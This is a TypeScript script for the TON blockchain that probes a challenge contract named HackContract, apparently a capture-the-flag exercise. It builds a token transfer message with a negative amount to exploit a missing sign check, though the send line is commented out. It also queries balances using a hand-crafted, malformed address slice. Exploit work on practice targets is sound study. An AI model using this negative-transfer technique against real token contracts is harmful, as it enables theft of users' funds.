import '@ton/test-utils';
import { Address, beginCell, Contract, ContractProvider, Slice, toNano, TupleBuilder } from '@ton/core';
import { NetworkProvider } from '@ton/blueprint';
import { crc32 } from 'node:zlib';

export async function run(provider: NetworkProvider) {
    const sender = provider.sender();
    if (!sender.address) throw new Error('Sender address is required');

    const hackAddress = Address.parse('EQApQZjzneh_r7_g2PFwNi8Mqsl477tOUo631pvhhjOhPy5h');
    const hackContract = provider.open(HackContract.fromAddress(hackAddress));
    const stranger = Address.parse('kQApQZjzneh_r7_g2PFwNi8Mqsl477tOUo631pvhhjOhP5Xr');

    const OP_TRANSFER = crc32('op::transfer');
    const transferTo = stranger;
    const transfer = beginCell().storeUint(OP_TRANSFER, 32).storeAddress(transferTo).storeInt(-1000000, 256).endCell();
    // await sender.send({ value: toNano('0.01'), to: hackAddress, body: transfer });

    // await new Promise(resolve => setTimeout(resolve, 1000));
    const owner = await hackContract.getOwner();
    console.log('owner', owner);
    console.log('owner balance', await hackContract.getBalanceOf(beginCell().storeAddress(owner).endCell().asSlice()));
    console.log(
        'stranger balance',
        await hackContract.getBalanceOf(beginCell().storeAddress(stranger).endCell().asSlice()),
    );
    const builder = beginCell()
        .storeUint(2, 2)
        .storeUint(0, 1)
        .storeInt(stranger.workChain, 8)
        .storeUint(stranger.hash.readUint32BE(), 32);
    console.log('stranger balance experiment', await hackContract.getBalanceOf(builder.endCell().asSlice()));

    console.log(
        'player balance',
        await hackContract.getBalanceOf(beginCell().storeAddress(sender.address).endCell().asSlice()),
    );
    console.log('total balance', await hackContract.getTotalSupply());
}

export class HackContract implements Contract {
    static fromAddress(address: Address) {
        return new HackContract(address);
    }

    readonly address: Address;

    private constructor(address: Address) {
        this.address = address;
    }

    async getOwner(provider: ContractProvider) {
        let builder = new TupleBuilder();
        let source = (await provider.get('owner', builder.build())).stack;
        return source.readAddress();
    }

    async getBalanceOf(provider: ContractProvider, account: Slice) {
        let builder = new TupleBuilder();
        builder.writeSlice(account);
        let source = (await provider.get('balanceOf', builder.build())).stack;
        return source.readBigNumber();
    }

    async getTotalSupply(provider: ContractProvider) {
        let builder = new TupleBuilder();
        let source = (await provider.get('totalSupply', builder.build())).stack;
        return source.readBigNumber();
    }
}
